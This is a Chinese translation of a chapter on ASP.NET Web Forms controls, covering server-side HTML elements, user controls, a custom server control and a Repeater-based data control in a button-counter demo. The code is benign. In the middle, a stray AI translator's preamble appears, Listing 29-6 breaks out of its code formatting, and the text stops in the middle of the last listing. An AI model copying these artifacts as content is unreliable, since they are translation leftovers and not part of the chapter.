该 Web Form 包含一个简单的表单，其中有一个`span`元素和一个将`form`提交到服务器的 Submit`button`。在清单 29-2 中，您可以看到`Default.aspx.cs`代码隐藏文件的内容。

**清单 29-2**. `Default.aspx.cs`文件的内容

```csharp
using System;

namespace WorkingWithControls {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            int countVal = (int)(Session["counter"] ?? 0);
            if (IsPostBack) {
                Session["counter"] = ++countVal;
            }
            counter.InnerText = countVal.ToString();
        }
    }
}
```

我们通过检索名为`counter`的会话数据项来处理`Load`事件，并在处理 POST 请求时递增其值。效果是单击 Submit 按钮会递增计数器，如图 29-1 所示。

![9781430242543_Fig29-01.jpg](img/9781430242543_Fig29-01.jpg)

**图 29-1**. 在`Default.aspx` Web Form 中单击按钮的效果

### 理解控件

术语*控件*指的是任何派生自`System.Web.UI.Control`的类。控件是 Web Forms 的一个特性，并集成到由`Page`类（它是我们代码隐藏类和从`ASPX`文件生成的动态类的基类）定义的生命周期中。为了描述控件的工作方式，我们将讨论在 ASP.NET 项目中会遇到的主要控件类别：

*   提供从`Page`代码隐藏类访问 HTML 元素的控件
*   自定义用户控件
*   自定义服务器控件
*   用于显示数据的内置控件
*   模拟桌面 UI 开发的内置控件

我们将涵盖每个类别，并解释它们的工作原理以及如何应用。我们还将向您展示不同类别控件所依赖的机制，以便您了解幕后发生的事情。我们将在后续章节中深入探讨细节，但我们将首先向您展示每个类别的一个简单示例，以便您在引入新概念和功能时有一个整体的参考框架。

![image](img/sq.jpg) **提示** 还有用于访问 ASP.NET 功能（如请求身份验证和验证）的内置控件，我们在第 25 章和第 30 章中进行了描述。

### 理解基控件类

所有控件类都派生自`System.Web.UI.Control`类。


您已经熟悉该类提供的一些功能，因为`System.Web.UI.Page`也是派生自该类——Web Form 的代码隐藏类本身也是控件。这意味着控件中使用的方法和属性与我们在本书示例中一直使用的相同，尽管我们是通过`Page`等子类提供的便捷属性来访问某些功能。在表 29-1 中，我们总结了`Control`类定义的最常用方法和属性。

**表 29-1. Control 类定义的属性和方法**

| 名称 | 描述 |
| --- | --- |
| `ClientID` `ClientIDMode` `ClientIDSeparator` `ID` `UniqueID` | 用于标识控件及其生成的 HTML 元素。我们将在第 31 章中解释这些属性的用法。 |
| `Context` | 返回一个`HttpContext`对象，通过它可以获取应用程序、请求和响应的详细信息；详见第 13 章。`Request`、`Response`和`ApplicationInstance`等便捷属性由`Page`等控件的子类定义，并非始终可用。 |
| `DataBind()` | 更新控件显示的数据；我们将在第 36 章和第 37 章中解释数据控件的用法。当更有效的方法是禁用视图状态时，通常会使用此方法，我们将在第 32 章中解释这一点。 |
| `FindControl(id)` | 通过 ID 定位控件；请参阅本章后面的“使用控件层次结构”一节。 |
| `HasControls()` | 如果控件包含子控件，则返回`true`。 |
| `Page` | 返回应用了此控件的`Page`实例，提供对 Web Form 的访问。 |
| `Parent` | 返回控件的父级；对于在 Web Form 顶层添加的控件，这将是`Page`实例。 |
| `ViewState` `ViewStateMode` | 用于配置和设置视图状态数据，我们将在第 33 章中详细描述。 |

我们将在后续章节中解释更复杂的属性，但就本章而言，需要注意的重要一点是，`Control`类为我们提供了访问应用程序其余部分的途径——要么通过`Context`属性（通过它可以访问请求和响应上下文以及缓存等功能），要么通过提供对同一 Web Form 中其他控件以及 Web Form 本身访问权限的属性。

您不会从`Control`类派生自定义控件，因为存在提供更专门功能的子类。我们将在探索控件工作方式时介绍这些子类，但此表将帮助您区分所有控件都可用的功能与特定类型控件独有的功能（我们将在本章后面描述不同的控件类型）。

### 使用控件以编程方式访问 HTML 元素

创建控件的最简单方法是将`runat`属性（值为`server`）添加到`ASPX`文件中的 HTML 元素。没有`runat`属性的 HTML 元素对 ASP.NET 是不可见的，只会原样写入响应中。当我们应用`runat`属性时，会向从`ASPX`文件生成的动态类中添加一个新字段，该字段的类型是`System.Web.UI.HtmlControls`命名空间中的一个类——我们创建了所谓的*服务器端 HTML 元素*。您可以在本章开头添加到示例项目的`Default.aspx` Web Form 中看到其工作原理示例。我们使用一个`span`元素来显示按钮被点击的次数，如下所示：

```
...
Button presses: <span id="counter"runat="server"></span>
...
```

如果您在解决方案资源管理器中展开`Default.aspx`项并打开`Default.aspx.designer.cs`文件，代码将如下所示（我们在列表中删除了注释并整理了文件内容）：

```
namespace WorkingWithControls {
    public partial class Default {
        protected System.Web.UI.HtmlControls.HtmlForm form1;
        protected System.Web.UI.HtmlControls.HtmlGenericControl counter;
    }
}
```

设计器文件显示了`ASPX`文件中的 HTML 元素如何映射到可在代码隐藏类中访问的变量。（我们在第 12 章中解释过，此文件在创建动态类时不会被使用，而是为了支持可视化设计工具而生成的，我们不推荐使用这些工具，也不在本书中介绍）。

我们的`span`元素的`id`属性值为`counter`，您可以看到有一个同名的`HTMLGenericControl`字段。`HtmlGenericControl`类是用于表示 HTML 元素的最基础的类，当命名空间中没有更具体的类时使用。（我们将在第 33 章中展示更复杂的服务器端 HTML 元素是如何表示的）。从`Default.aspx.cs`代码隐藏文件中，我们使用`HtmlGenericControl`字段来管理`span`元素写入响应的方式，如下所示：

```
...
counter.InnerText = countVal.ToString();
...
```

我们使用`InnerText`属性来设置元素的内容，使其显示按钮被点击的次数（我们使用第 18 章中描述的会话状态功能来跟踪该次数）。如果您使用过浏览器 DOM API，您会注意到`InnerText`属性的名称与`DOMElement`对象定义的属性之一一致，并且在大多数情况下，通过控件处理 HTML 元素与在客户端处理 HTML 元素类似。我们在表 29-2 中展示了`HtmlGenericControl`类定义的基本属性，并将在第 33 章中深入探讨其详细功能。

![image](img/sq.jpg) **提示** 如果您对 DOM API 一无所知，请不要担心。在第 4 章中，我们介绍了 jQuery 作为在浏览器中操作 HTML 元素的更好方式，jQuery 会替我们处理 DOM API。在第 4 部分中，当我们查看支持客户端开发的 ASP.NET 功能时，您将看到 DOM 操作的示例。

**表 29-2. HtmlGenericControl 类定义的基本属性**

| 名称 | 描述 |
| --- | --- |
| `Attributes` | 返回已应用于元素的属性集合。 |
| `InnerText` | 获取或设置元素开始和结束标签之间的文本。 |
| `InnerHtml` | 获取或设置元素开始和结束标签之间的 HTML。 |
| `Style` | 返回将直接应用于元素的 CSS 属性和值集合（而不是通过`style`元素和选择器）。 |

您可以通过启动应用程序、请求`Default.aspx` Web Form 并查看发送到浏览器的 HTML 源代码来查看结果，其中将包含如下所示的`span`元素：

```
Button presses: <span id="counter">6</span>
```

`runat`属性不会包含在结果中，并且`span`元素的内容被设置为我们的数值。在第 33 章中，我们将向您展示用于表示 HTML 元素的控件范围及其提供的功能。

### 使用自定义控件生成 HTML 片段

*用户控件*允许我们创建可重用的功能块，以便在我们的项目中的不同位置、多个 Web Form 中甚至同一 Web Form 中的多个位置生成相同的 HTML 片段。



用户控件与 Web Forms 类似，都包含一个带有标记和代码片段的文件，由此生成分部类并与代码隐藏类一起编译（我们在第 12 章中解释了 Web Forms 的工作原理）。我们将在第 31 章中全面介绍用户控件，但为了演示一个简单的用户控件，我们使用 Visual Studio 的`Web User Control`项模板向项目添加了一个名为`ButtonCountUserControl.ascx`的新项。你可以在清单 29-3 中看到`ButtonCountUserControl.ascx`文件的内容。

**清单 29-3**. `ButtonCountUserControl.ascx`文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true" 
    CodeBehind="ButtonCountUserControl.ascx.cs" 
    Inherits="WorkingWithControls.ButtonCountUserControl" %>

<div>
    User Control Button presses: <span id="counter" runat="server"></span>
</div>
<div>
    <button name="button" value="userControl" type="submit">
    Submit (User Control)</button>
</div>
```

`ASCX`文件是用户控件在 Web Forms 中对应的`ASPX`文件。我们使用`Control`指令设置控件，并定义用户控件添加到 Web Form 时将生成的片段。我们定义了一个 HTML 片段，它与 Web Form 中已有的内容类似——有一个用于显示计数器值的`span`元素，以及一个点击后会递增计数器的`button`。通过重新创建相同的简单功能，我们可以向您展示每种控件类别的工作方式，并强调所有控件共有的特性。在清单 29-4 中，你可以看到`ButtonCountUserControl.ascx.cs`代码隐藏文件的内容。

**清单 29-4**. `ButtonCountUserControl.ascx.cs`文件的内容

```
using System;

namespace WorkingWithControls {
    public partial class ButtonCountUserControl : System.Web.UI.UserControl {

        protected void Page_Load(object sender, EventArgs e) {
            int countVal = (int)(Session["user_control_counter"] ?? 0);
            if (IsPostBack && Request.Form["button"] == "userControl") {
                Session["user_control_counter"] = ++countVal;
            }
            counter.InnerText = countVal.ToString();
        }
    }
}
```

这与我们在 Web Form 代码隐藏文件中使用的代码相同，但做了几个简单的更改。首先，我们检查哪个`button`被点击了，这是通过查找与分配给`button`元素的`id`相匹配的表单值来实现的。（我们在第 30 章中详细解释了 ASP.NET 如何处理表单）。第二个更改是我们使用了一个名为`user_control_counter`的会话状态值，以便能够跟踪控件定义的用户按钮被点击的次数。

用户控件的代码隐藏类是`System.Web.UI.UserControl`，它定义了一些便利属性，可以更轻松地访问应用程序上下文对象和请求的详细信息。总体效果是使使用用户控件类似于使用 Web Forms。我们在表 29-3 中描述了这些附加属性。

**表 29-3.** `UserControl`类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Application` | 返回一个用于缓存的`HttpApplicationState`对象；详情请参见第 18 章。 |
| `Attributes` | 返回在 Web Form 中声明控件时使用的属性集合。我们在第 31 章中解释了如何使用属性来配置自定义控件。 |
| `Cache` | 返回一个`Cache`对象，我们在第 19 章中描述过。 |
| `IsPostBack` | 当请求是回发时返回`true`。请小心使用此属性——回发并不总是 POST 请求，正如我们在第 30 章中解释的那样。 |
| `Request` | 返回一个描述当前请求的`HttpRequest`对象。 |
| `Response` | 返回当前请求的`HttpResponse`对象。 |
| `Server` | 返回一个`HttpServerUtility`对象——用于编码内容（参见第 12 章）和控制请求执行（参见第 17 章）。 |
| `Session` | 返回一个用于存储会话数据的`HttpSessionState`对象——参见第 18 章。 |

我们必须先注册用户控件才能使用它们，清单 29-5 显示了我们对`Default.aspx`所做的更改，以便应用该用户控件。我们将在第 31 章中详细解释控件注册的工作原理，但简而言之，`Register`指令告诉 ASP.NET，当遇到`CC:Button`元素时，它应该应用我们的用户控件来生成一个 HTML 片段，以便包含在发送给浏览器的响应中。

![image](img/sq.jpg) **提示** 本章示例中如此依赖会话状态的原因是，处理每个请求时都会创建控件类的新实例。这意味着我们不能使用实例变量来维护状态数据，而必须使用第 18 章中描述的功能之一。会话状态在本章中符合我们的需求，因为我们想要统计一系列请求期间按钮点击的次数——我们不使用应用程序状态，因为我们不希望所有用户看到相同的值；我们也不使用配置文件数据，因为我们不希望结果是持久的。我们本可以使用视图状态，但我们将此作为第 32 章的深入主题。通过排除法，本章的示例就只剩下会话状态了。

**清单 29-5**. 在`Default.aspx`文件中注册用户控件

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithControls.Default" %>

<%@ Register TagPrefix="CC"  TagName="UCButton" Src="~/ButtonCountUserControl.ascx" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-top: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Button presses: <span id="counter" runat="server"></span>
        </div>
        <div>
            <button type="submit">Submit</button>
        </div>

        <CC:UCButton ID="userControl" runat="server" />
    </form>
</body>
</html>
```

您可以通过启动应用程序并点击浏览器中显示的按钮来查看控件的效果，如图 29-2 所示。

![9781430242543_Fig29-02.jpg](img/9781430242543_Fig29-02.jpg)

**图 29-2**. 向 Web Form 添加用户控件

尽管这个示例非常简单，但它展示了一些非常重要的概念，这些概念对于理解用户控件的工作方式至关重要，如下节所述。其中一些主题适用于所有控件，但我们在此处进行解释，因为这是本书本部分中创建的第一个自定义控件。

#### 嵌套控件

请注意，我们在清单 29-3 的`ButtonCountUserControl.ascx`文件中，将`runat`属性应用到了`span`元素上，如下所示：

```
... User Control Button presses: <span id="counter"runat="server"></span>
...
```


用户控件易于使用的原因之一是我们可以使用其他控件（包括其他用户控件）来构建它们。我们在此创建的效果是在用户控件内部嵌套了一个`HTMLGenericControl`控件。ASP.NET 使得处理嵌套控件变得容易；例如，我们能够为嵌套的`span`元素分配`id`为`counter`，尽管`Default.aspx`文件中已经有一个同`id`的`span`元素。简而言之，我们无需担心控件将被应用于何处，以及响应中其他元素可能与控件内容发生冲突。在用户控件的代码隐藏类中，我们只需引用`counter`属性，我们的更改就会应用于响应中的正确元素：

```
... counter.InnerText = countVal.ToString(); ...
```

这与我们在`Default.aspx.cs`代码隐藏文件中用于更新另一个`span`元素的语句相同。我们喜欢这种分段方式，因为它使得在项目中的多个 Web 窗体中重用用户控件变得容易，而无需担心 ASPX 文件（或其他控件）中的其余内容。HTML 规范要求每个`id`属性值在 HTML 文档中是唯一的，通过查看浏览器中 HTML 响应的源代码，您可以看到我们的两个`control`元素是如何被处理的。以下是用户控件生成的标记：

```
... <div>User Control Button presses: <span id="userControl_counter">5</span></div> <div><button name="button" value="userControl" type="submit">     Submit (User Control)</button> </div> ...
```

我们在 ASCX 文件中设置的`id`属性值已被替换为`userControl_counter`，它是我们在清单 29-5 中分配给用户控件的`id`（`userControl`）和我们分配给`span`元素的`id`（`control`）的组合。ASP.NET 总是重写`id`属性值以反映它们在控件层次结构中的位置。

### 共享状态和请求处理

`id`属性的处理方式给人的印象是控件彼此隔离，并且与它们所应用的 Web 窗体隔离。实际上，控件紧密集成到页面生命周期中，并共享公共状态数据，包括会话状态。控件*确实*有自己的视图状态数据，我们将在第 32 章中向您展示如何使用这些数据。

您可以通过单击`Default.aspx` Web 窗体中的`Submit (User Control)`按钮来查看控件和 Web 窗体如何通过生命周期进行交互：您将看到结果中显示的两个计数器都会递增。

发生这种情况是因为当表单提交给 ASP.NET 时，Web 窗体代码隐藏类和用户控件代码隐藏类都会收到`Load`事件。我们向用户控件代码添加了一个额外的检查，以便仅当单击`Submit (User Control)`按钮时才更新其计数器，但 Web 窗体代码将响应任何回发，无论触发请求的元素是什么。

因此，虽然 ASP.NET 使得处理嵌套控件变得容易，但我们在处理请求时必须小心，并记住我们正在处理一个紧密集成的生命周期，我们在第 16 章中对此进行了解释。

在使用状态数据时我们也必须小心，我们在第 18 章中对此进行了描述。`UserControl`基类定义的`Session`属性返回与 Web 窗体及其包含的每个其他控件相同的`HttpSessionState`对象，并且没有针对重用键的自动保护。这可能导致诸如`user`或`timestamp`之类的键名出现问题，这些键名往往是流行的选择，并导致不同的组件尝试使用相同的键存储不同类型的数据。

解决此问题的最常见方法是使用代码隐藏类的完全限定名称作为键名的一部分——例如，在用户控件中，我们可以使用`WorkingWithControls.ButtonCountUserControl.Counter`作为键来存储按钮点击次数。这些键名相当笨拙，我们倾向于将它们与我们在第 7 章中介绍的那种辅助类结合使用。

### 单一表单元素

Web 窗体只能包含一个应用了`runat`属性的`form`元素——即一个服务器端`form`元素。这就是为什么我们在 ASCX 文件中定义的 HTML 片段没有使用`form`元素，即使我们使用了一个`type`属性设置为`submit`的`button`。

用于表示`form`元素的控件会向响应中添加内容以支持一些重要的 ASP.NET 功能——这包括视图状态数据，例如，我们在第 18 章中介绍了它，并在第 32 章中详细回顾了它。您可以使用未应用`runat`属性的`form`元素，但某些功能将无法按预期工作，并且像`IsPostBack`这样的属性将返回`false`，即使对于 HTTP POST 请求也是如此——相反，如果您向 Web 窗体添加多个服务器端`form`元素，则会收到错误。我们在第 30 章中解释了 ASP.NET 如何处理表单，以及回发的真正含义以及如何控制整个过程。

### 选择用户控件还是服务器控件

用户控件和服务器控件都允许您创建自定义控件，并且可用于创建相同类型的功能。用户控件更易于创建；在 ASCX 文件中编写 HTML 很容易，并且您可以使用其他控件和代码块。用户控件并不完美——它们很难打包以在多个项目中使用，并且当您始终希望生成具有少量动态内容的相同 HTML 片段时，它们效果最好。

服务器控件更难编写，因为您必须使用 C# 语句生成输出——但这意味着您可以生成非 HTML 内容（如 XML 或 JSON 数据），并且可以轻松地将控件打包到可在不同项目中使用的程序集中。当您想要生成一系列完全不同的内容片段时，服务器控件也更合适——您可以使用用户控件来做到这一点，但这会变得相当复杂。在接下来的章节中，我们将向您展示用户控件和服务器控件的更复杂示例。

### 使用自定义服务器控件

服务器控件执行与用户控件相同的角色，但被定义为单个 C# 类。不支持声明性 HTML 文件，并且服务器端 HTML 元素和基于其他控件构建等功能不可用。但这并不是说服务器控件不那么有用——它们可用于生成 HTML 以外的其他格式的内容，并且可以打包并在多个项目中重用（这是用户控件难以做到的）。我们在第 31 章中详细描述了服务器控件，但为了给出一个简单的示例，我们向示例项目添加了一个名为`ButtonCountServerControl.cs`的类文件。您可以在清单 29-6 中看到此文件的内容。

***清单 29-6***。`ButtonCounterServerControl.cs`文件的内容

```
using System.Web.UI;
using System.Web.UI.WebControls;

namespace WorkingWithControls {
    public class ButtonCounterServerControl : WebControl {
        protected override void RenderContents(HtmlTextWriter output) {
            int countVal = (int)(Page.Session["server_control_counter"] ?? 0);
            if (Page.IsPostBack && Page.Request.Form["button"] == "serverControl") {
                Page.Session["server_control_counter"] = ++countVal;
            }
            output.
```



`RenderBeginTag(HtmlTextWriterTag.Div)`;  
`output.Write("服务器控件按钮点击次数：");`  
`output.RenderBeginTag(HtmlTextWriterTag.Span)`;  
`output.Write(countVal)`;  
`output.RenderEndTag()`;  
`output.RenderEndTag()`;  

`output.RenderBeginTag(HtmlTextWriterTag.Div)`;  
`output.AddAttribute(HtmlTextWriterAttribute.Name, "button");`  
`output.AddAttribute(HtmlTextWriterAttribute.Value, "serverControl");`  
`output.AddAttribute(HtmlTextWriterAttribute.Type, "submit");`  
`output.RenderBeginTag(HtmlTextWriterTag.Button)`;  
`output.Write("提交（服务器控件）");`  
`output.RenderEndTag()`;  
`output.RenderEndTag()`;  

服务器控件的基类是 `System.Web.UI.WebControl`，它允许我们重写 `RenderContents` 方法，以生成我们希望包含在响应中的内容。`WebControl` 类派生自 `Control` 类，并定义了表 29-4 中描述的附加属性和方法。（我们省略了一组将 CSS 样式应用于控件的属性——我们不倾向于直接将样式应用于元素。我们将在第 33 章中展示如何生成可与 CSS 选择器一起使用的内容。）

### 表 29-4. WebControl 类定义的属性和方法

| 名称 | 描述 |
| --- | --- |
| `Attributes` | 返回在 Web 窗体中声明控件时使用的属性集合。我们将在第 31 章中解释如何使用属性来配置自定义控件。 |
| `CssClass` | 指定一个 CSS 类的名称，该控件生成的主元素应被分配到这个类。在第 34 章中，当我们配置一个派生自 `WebControl` 的控件来显示错误消息时，可以看到此属性的使用示例。 |
| `HasAttributes` | 如果控件在应用于 Web 窗体时已通过属性进行配置，则返回 `true`。 |
| `RenderContents(writer)` | 当 ASP.NET 框架希望将控件输出包含在发送给客户端的响应中时调用。 |

这组成员可能看起来很少，但在服务器控件中，所有工作都在 `RenderContents` 方法中完成。当 ASP.NET 框架准备好让控件生成其内容以包含在发送给客户端的响应中时，会调用该方法。

`RenderContents` 方法的参数是一个 `HtmlTextWriter` 对象，它旨在使创建 HTML 元素更加容易。我们在表 29-5 中描述了示例中使用的 `HtmlTextWriter` 方法，并将在第 31 章中深入探讨此类。任何类在通过代码语句生成 HTML 时都有其局限性，这就是为什么阅读清单 29-6 可能具有挑战性的原因。

![image](img/sq.jpg) **提示** 请注意我们对创建 HTML 元素的 C# 语句进行缩进的方式。我们这样做是为了更容易在语句和它们创建的 HTML 元素之间建立关联。使用 C# 代码创建 HTML 元素时很容易陷入困境，大多数程序员都会养成这样的习惯。

### 表 29-5. ButtonCounterServerControl 类中的 HtmlTextWriter 方法

| 名称 | 描述 |
| --- | --- |
| `RenderBeginTag(tag)` | 为新的 HTML 元素写入一个开始标签，该元素由 `HtmlTextWriterTag` 枚举中的一个值指定。自上次调用 `RenderBeginTag` 方法以来由 `AddAttribute` 方法指定的属性会被添加到该标签中。 |
| `RenderEndTag()` | 为最近通过 `RenderBeginTag` 方法开始的元素写入结束标签。 |
| `AddAttribute(name, value)` | 添加一个属性，该属性将被添加到调用 `RenderBeginTag` 方法时创建的标签中。 |
| `Write(data)` | 写入一个数据值，该值将被插入到当前打开的元素中。此方法有适用于多种不同类型以及用于创建格式化字符串的版本。 |

使用该表，您可以看到我们的服务器控件所做的与我们在上一节中创建的用户控件完全相同——它生成 `div`、`span` 和 `button` 元素，并使用会话状态功能来跟踪按钮被按下的次数。

当然，区别在于服务器控件类负责处理请求并生成 HTML，而在用户控件中，这项工作被拆分为 `ASPX` 文件和代码隐藏文件。`WebControl` 基类在提供用于访问上下文对象的便捷属性方面并不多，因此我们必须通过 `Page` 属性来获取会话信息和请求细节，该属性返回添加了该控件的 `Page` 对象。（我们也可以通过 `Context` 属性访问相同的功能，该属性返回一个 `HttpContext` 对象。）

我们必须注册服务器控件并将其应用于 Web 窗体，您可以在清单 29-7 的 `Default.aspx` 文件中看到我们是如何做到这一点的。

***清单 29-7***. 在 Default.aspx 文件中注册并使用服务器控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithControls.Default" %>

<%@ Register TagPrefix="CC"  TagName="UCButton" Src="∼/ButtonCountUserControl.ascx" %>
<%@ Register Assembly="WorkingWithControls" TagPrefix="SC"
    Namespace="WorkingWithControls" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-top: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            按钮点击次数：<span id="counter" runat="server"></span>
        </div>
        <div><button type="submit">提交</button></div>
        <CC:UCButton ID="userControl" runat="server" />
        <SC:ButtonCounterServerControl ID="serverControl" runat="server" />
    </form>
</body>
</html>
```

我们使用 `Register` 指令来定义将用于在 Web 窗体中应用服务器控件的标签。用于服务器控件的属性与我们用于 Web 控件的属性不同，我们将在第 31 章中解释它们的含义。对于本章，只需知道我们已经注册了服务器控件，因此可以像这样应用它：

```
... <SC:ButtonCounterServerControl ID="serverControl" runat="server" /> ...
```

您可以通过启动应用程序并请求 `Default.aspx` Web 窗体来查看服务器控件的实际运行情况，如图 29-3 所示。

![9781430242543_Fig29-03.jpg](img/9781430242543_Fig29-03.jpg)

图 29-3. 将服务器控件添加到 Default.aspx Web 窗体

服务器控件与 Web 控件共享一些共同特性，包括共享状态数据（这就是为什么我们必须使用单独的会话键来跟踪按钮点击的原因）以及依赖单个服务器端表单元素来实现视图状态（我们将在第 30 章中解释）。

### 使用控件显示数据

ASP.NET 附带了一系列用于显示数据的内置控件，称为*数据控件*。这些控件过去依赖于一组复杂的类来访问和格式化数据，但这是 ASP.NET 4.5 中经过彻底改造的领域，整个流程已得到简化和优化。


好的，作为一名高级文档工程师和翻译员，我将严格遵循您提供的注意事项和示例格式，将给定的英文文本翻译成中文。



我们过去常常尽量避免使用这些控件来处理除最复杂数据集之外的所有情况，但现在我们发现使用数据控件来显示数据既简单又容易。我们将在第 36 章和第 37 章中详细介绍数据控件，但在本章中，我们将在用户控件中使用`Repeater`控件来进行更多的按钮点击计数。（我们可以直接将`Repeater`控件应用于 Web 窗体，但用户控件易于使用，并且允许我们演示特定功能。）

我们使用 Visual Studio 的`Web User Control`项模板创建了`TripleButtonControl.ascx`文件，其内容见清单 29-8。

**清单 29-8**。`TripleButtonControl.ascx`文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true" ViewStateMode="Disabled"
    CodeBehind="TripleButtonControl.ascx.cs"
    Inherits="WorkingWithControls.TripleButtonControl" %>

<div>
    <asp:Repeater ItemType="WorkingWithControls.ButtonCountResult"
            SelectMethod="GetClickCounts" runat="server">
        <ItemTemplate>
            <div>Button <%# Item.Index %> presses: <%# Item.Count %></div>
        </ItemTemplate>
    </asp:Repeater>
</div>
<div>
    <asp:Repeater ItemType="WorkingWithControls.ButtonCountResult"
        SelectMethod="GetClickCounts" runat="server">
        <ItemTemplate>
            <button name="button" value="<%# Item.Index %>"
                type="submit">Button <%# Item.Index %></button>
        </ItemTemplate>
    </asp:Repeater>
</div>
```

我们创建了一个包含两个`Repeater`控件的用户控件——一个`Repeater`生成一组`button`元素，另一个报告每个`button`被点击的次数。`Repeater`是最简单的数据控件；它为从代码隐藏文件中的方法获取的集合中的每个数据对象生成相同的元素集。`Repeater`控件生成的内容由`ItemTemplate`元素定义，并充当每个数据项重复使用的模板——这是所有数据控件共有的特性，也是该类别的名称来源。

![image](img/sq.jpg) **提示** 请注意，我们在`Control`指令中将`ViewStateMode`属性设置为`Disabled`。我们将在第 32 章中详细解释视图状态的工作原理，但简而言之，如果我们保持视图状态启用，则控件显示的数据在按钮被点击时将不会更新。正如您将了解到的（以及我们在第 18 章中提到的），视图状态功能试图提供帮助，但常常只会碍事。在下一节中，我们将使用`Page`的`PreRender`事件更新控件，这会在视图状态数据加载后更新控件，这依赖于我们在第 16 章中描述的页面/控件生命周期事件。

使用数据控件时，我们使用`SelectMethod`属性指定将提供数据的代码隐藏方法的名称，并使用`ItemType`属性指定我们将使用的数据对象的类型——还有其他与数据相关的属性，我们将在第 35 章中全面介绍数据绑定功能时进行解释。

在`Repeater`控件模板内部，我们可以在数据绑定代码块中使用特殊的`Item`关键字来引用当前正在处理的数据项。在我们的示例中，我们引用了由数据类型定义的`Index`和`Count`属性，您可以在清单 29-9（即`TripleButtonControl.ascx.cs`代码隐藏文件）中看到其定义。

**清单 29-9**。`TripleButtonControl.ascx.cs`文件的内容

```
using System;
using System.Web.UI;

namespace WorkingWithControls {
    public class ButtonCountResult {
        public int Index { get; set; }
        public int Count { get; set; }
    }

    public partial class TripleButtonControl : UserControl {
        protected void Page_Load(object sender, EventArgs e) {
            int index;
            if (IsPostBack && int.TryParse(Request.Form["button"], out index)) {
                GetClickCounts()[index].Count++;
            }
        }

        public ButtonCountResult[] GetClickCounts() {
            ButtonCountResult[] data;
            if ((data = (ButtonCountResult[])Session["triple_data"]) == null) {
                Session["triple_data"] = data = new ButtonCountResult[3];
                for (int i = 0; i < data.Length; i++) {
                    data[i] = new ButtonCountResult { Index = i };
                }
            }
            return data;
        }
    }
}
```

我们使用`ButtonCountResult`类将数据值传递给`Repeater`控件，描述我们想要显示的每个按钮及其被点击的次数。我们将这种类称为*视图模型*，这是从 MVC 框架中借用的术语。Web Forms 中没有这种类的术语，它存在的唯一目的是让我们能够向用户显示数据，并且不属于模拟业务流程及其可执行操作的更广泛类集（通常称为*模型*）。我们的视图模型定义了我们在`Repeater`控件模板的数据绑定代码块中引用的`Index`和`Count`属性。代码隐藏类通过递增被点击按钮的计数器来处理`Load`事件。`GetClickCounts`方法使用会话数据来存储和检索包含三个`ButtonCountResult`对象的数组。

![image](img/sq.jpg) **提示** `Page_Load`方法是`protected`的，因为我们希望子类能够覆盖我们对`Load`事件的处理，而不允许其他类调用该方法。`GetClickCounts`方法是`public`的，以便`Repeater`控件类可以调用它。

在清单 29-10 中，您可以看到我们如何使用`Register`指令注册用户控件，并将其应用于`Default.aspx` Web 窗体。请注意，我们不需要注册`Repeater`控件；这些控件已在更高级别的配置文件中配置为可用（我们在第 27 章中对此进行了解释）。

**清单 29-10**。注册用户控件并将其应用于`Default.aspx`文件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithControls.Default" %>

<%@ Register TagPrefix="CC"  TagName="UCButton" Src="∼/ButtonCountUserControl.ascx" %>
<%@ Register Assembly="WorkingWithControls" TagPrefix="SC"
    Namespace="WorkingWithControls" %>
<%@ Register TagPrefix="CC"  TagName="UCTriple" Src="∼/TripleButtonControl.ascx" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-top: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Button presses: <span id="counter" runat="server"></span>
        </div>
        <div><button type="submit">Submit</button></div>
        <CC:UCButton ID="userControl" runat="server" />
        <SC:ButtonCounterServerControl ID="serverControl" runat="server" />
        <CC:UCTriple ID="tripleControl" runat="server" />
    </form>
</body>
</html>
```

总体效果与我们创建的其他控件类似，不同之处在于此控件管理三个按钮，这些按钮是使用数据控件生成和报告的，如图 29-4 所示。

![9781430242543_Fig29-04.jpg](img/9781430242543_Fig29-04.jpg)

图 29-4




### 使用数据控件

数据控件拥有众多功能和选项，我们将在第 36 章和第 37 章中向你展示一些更复杂的示例。

### 使用控件模拟桌面开发

我们将演示的最后一类控件，试图在 Web 应用程序中重现桌面风格的 UI 开发，正如我们在第 2 章中所述。这些控件在我们自己的项目中使用得最少，因为它们会在应用程序功能与实现这些功能的 HTML 元素之间建立一层抽象。我们认为，开发者需要了解 HTML 和 HTTP 的工作原理才能创建出色的 Web 应用程序，而这些控件所使用的模型反而会阻碍开发，并导致长期的维护问题。

我们在`Default.aspx`文件中使用这些被称为*富 UI 控件*的控件，实现了按钮点击计数演示，如清单 29-11 所示。

***清单 29-11***. 在`Default.aspx`文件中使用桌面风格 UI 控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithControls.Default" %>

<%@ Register TagPrefix="CC"  TagName="UCButton" Src="∼/ButtonCountUserControl.ascx" %>
<%@ Register Assembly="WorkingWithControls" TagPrefix="SC" Namespace="WorkingWithControls" %>
<%@ Register TagPrefix="CC"  TagName="UCTriple" Src="∼/TripleButtonControl.ascx" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-top: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Button presses: <span id="counter" runat="server"></span>
        </div>
        <div><button type="submit">Submit</button></div>
        <CC:UCButton ID="userControl" runat="server" />
        <SC:ButtonCounterServerControl ID="serverControl" runat="server" />
        <CC:UCTriple ID="tripleControl" runat="server" />
        <div>
            UI Button presses:
